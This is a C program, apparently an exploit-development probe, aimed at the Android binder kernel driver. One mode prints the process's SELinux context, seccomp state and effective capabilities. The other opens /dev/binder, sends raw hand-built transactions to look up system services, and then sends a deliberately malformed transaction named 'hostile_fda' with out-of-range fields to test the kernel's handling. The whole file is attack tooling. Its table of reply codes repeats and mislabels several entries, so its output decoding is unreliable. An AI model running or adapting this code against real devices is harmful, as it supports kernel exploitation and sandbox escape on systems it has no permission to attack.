#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>
#include <sched.h>

struct kbwr {
    uint64_t write_size;
    uint64_t write_consumed;
    uint64_t write_buffer;
    uint64_t read_size;
    uint64_t read_consumed;
    uint64_t read_buffer;
};

static const char *br_name(unsigned int w) {
    switch (w) {
    case 0x7201: return "BR_OK";
    case 0x7202: return "BR_TRANSACTION_COMPLETE";
    case 0x7203: return "BR_INCREFS/TO";
    case 0x7204: return "BR_DEAD_REPLY?";
    case 0x7205: return "BR_DEAD_REPLY";
    case 0x7206: return "BR_TRANSACTION_COMPLETE";
    case 0x7207: return "BR_INCREFS";
    case 0x7208: return "BR_ACQUIRE";
    case 0x7209: return "BR_RELEASE";
    case 0x720a: return "BR_DECREFS";
    case 0x720b: return "BR_ATTEMPT_ACQUIRE";
    case 0x720c: return "BR_NOOP";
    case 0x720d: return "BR_SPAWN_LOOPER";
    case 0x7210: return "BR_DEAD_BINDER";
    case 0x7211: return "BR_FAILED_REPLY";
    case 0x7212: return "BR_CLEAR_DONE";
    case 0x80007200: return "BR_ERROR";
    case 0x40407201: return "BR_TRANSACTION";
    case 0x40407203: return "BR_REPLY";
    default: return "?";
    }
}

static int bdev = -1;
static unsigned char *rmap = NULL;
static unsigned char *rbuf = NULL;
static const size_t RBUF = 8192;
static const size_t RMAP = 1 << 17;

static int bopen(void) {
    bdev = open("/dev/binder", O_RDWR | O_CLOEXEC);
    if (bdev < 0) return -1;
    rmap = mmap(NULL, RMAP, PROT_READ, MAP_PRIVATE, bdev, 0);
    if (rmap == MAP_FAILED) {
        close(bdev);
        bdev = -1;
        return -1;
    }
    rbuf = calloc(1, RBUF);
    if (!rbuf) return -1;
    int v = 8;
    ioctl(bdev, 0xc0046209UL, &v);
    unsigned int cmd = 0x0000630c;
    struct kbwr b;
    memset(&b, 0, sizeof(b));
    b.write_size = 4;
    b.write_buffer = (uint64_t)(uintptr_t)&cmd;
    b.read_size = 0;
    b.read_buffer = 0;
    ioctl(bdev, 0xc0306201UL, &b);
    return 0;
}

static long btx(unsigned int code, unsigned int flags, void *dptr, uint64_t dsize, void *optr, uint64_t osize) {
    unsigned char wb[4 + 64];
    struct kbwr b;
    memset(wb, 0, sizeof(wb));
    *(unsigned int *)wb = 0x40406300U;
    unsigned char *t = wb + 4;
    *(unsigned int *)(t + 0) = 0;
    *(unsigned int *)(t + 16) = code;
    *(unsigned int *)(t + 20) = flags;
    memcpy(t + 32, &dsize, 8);
    memcpy(t + 40, &osize, 8);
    uint64_t dp = (uint64_t)(uintptr_t)dptr;
    uint64_t op = (uint64_t)(uintptr_t)optr;
    memcpy(t + 48, &dp, 8);
    memcpy(t + 56, &op, 8);
    memset(&b, 0, sizeof(b));
    b.write_size = sizeof(wb);
    b.write_buffer = (uint64_t)(uintptr_t)wb;
    b.read_size = RBUF;
    b.read_buffer = (uint64_t)(uintptr_t)rbuf;
    errno = 0;
    long r = ioctl(bdev, 0xc0306201UL, &b);
    return r < 0 ? -(long)errno : (long)b.read_consumed;
}

static void dump_words(unsigned long long n, const char *tag) {
    unsigned long long cnt = n / 4;
    if (cnt > 12) cnt = 12;
    printf("  %-26s", tag);
    for (unsigned long long i = 0; i < cnt; i++) {
        unsigned int w = *(unsigned int *)(rbuf + i * 4);
        printf(" 0x%08x(%s)", w, br_name(w));
    }
    printf("\n");
}

static int scan_reply(int *handle) {
    unsigned long long n = RBUF;
    for (unsigned long long i = 0; i + 8 <= n; i += 4) {
        unsigned int w = *(unsigned int *)(rbuf + i);
        if (w == 0x40407203) {
            if (handle) *handle = (int)*(unsigned int *)(rbuf + i + 4);
            return 1;
        }
        if (w == 0x7211 || w == 0x7205) return w == 0x7211 ? -1 : -2;
        if ((w & 0xffffff00) == 0x7200 && w != 0x720c) return -3;
    }
    return 0;
}

static int read_replies(void) {
    struct kbwr b;
    memset(&b, 0, sizeof(b));
    b.write_size = 0;
    b.write_buffer = 0;
    b.read_size = RBUF;
    b.read_buffer = (uint64_t)(uintptr_t)rbuf;
    struct pollfd p;
    p.fd = bdev;
    p.events = POLLIN;
    p.revents = 0;
    int pr = poll(&p, 1, 300);
    if (pr <= 0) return -1;
    errno = 0;
    long r = ioctl(bdev, 0xc0306201UL, &b);
    if (r < 0) return -errno;
    return (int)b.read_consumed;
}

static void get_service(const char *name) {
    unsigned char d[64];
    memset(d, 0, sizeof(d));
    int len = (int)strlen(name);
    if (len > 24) len = 24;
    *(int *)d = len;
    for (int i = 0; i < len; i++) d[4 + i * 2] = (unsigned char)name[i];
    uint64_t dsize = (uint64_t)(4 + (len + 1) * 2);
    long r = btx(1, 0, d, dsize, NULL, 0);
    printf("  tx %-20s write_ret=%ld\n", name, r);
    dump_words((unsigned long long)RBUF, "write-phase");
    int rd = read_replies();
    printf("  read %-17s got=%d\n", name, rd);
    if (rd > 0) {
        dump_words((unsigned long long)rd, "read-phase");
        int h = -999;
        int s = scan_reply(&h);
        if (s == 1) printf("  => HANDLE %d\n", h);
        else printf("  => no reply handle (state=%d)\n", s);
    }
}

static void cmd_bt(void) {
    if (bopen() != 0) {
        printf("binder open failed errno=%d\n", errno);
        return;
    }
    printf("binder opened, mmap=%p\n", (void *)rmap);
    get_service("media.player");
    get_service("activity");
    unsigned char d[64];
    unsigned char o[16];
    memset(d, 0, sizeof(d));
    memset(o, 0, sizeof(o));
    *(unsigned int *)o = 0;
    *(unsigned int *)(o + 4) = 24;
    memset(d, 0, 24);
    *(unsigned int *)d = 6;
    *(unsigned int *)(d + 4) = 0x7f;
    *(unsigned long *)(d + 8) = 0x7fffffffUL;
    long r = btx(1, 0x7f, d, 24, o, 8);
    printf("  tx hostile_fda       write_ret=%ld\n", r);
    dump_words((unsigned long long)RBUF, "write-phase");
    int rd = read_replies();
    printf("  read hostile_fda     got=%d\n", rd);
    if (rd > 0) dump_words((unsigned long long)rd, "read-phase");
    close(bdev);
}

static void cmd_env(void) {
    char buf[256];
    FILE *f;
    printf("uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid());
    f = fopen("/proc/self/attr/current", "r");
    if (f) {
        if (fgets(buf, sizeof(buf), f)) printf("selinux=%s", buf);
        fclose(f);
    }
    f = fopen("/proc/self/status", "r");
    if (f) {
        while (fgets(buf, sizeof(buf), f)) {
            if (!strncmp(buf, "Seccomp:", 8) || !strncmp(buf, "CapEff:", 7) || !strncmp(buf, "NoNewPrivs:", 11)) printf("%s", buf);
        }
        fclose(f);
    }
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2) {
        printf("usage: %s env|bt\n", argv[0]);
        return 1;
    }
    if (!strcmp(argv[1], "env")) cmd_env();
    else if (!strcmp(argv[1], "bt")) cmd_bt();
    else printf("unknown %s\n", argv[1]);
    return 0;
}
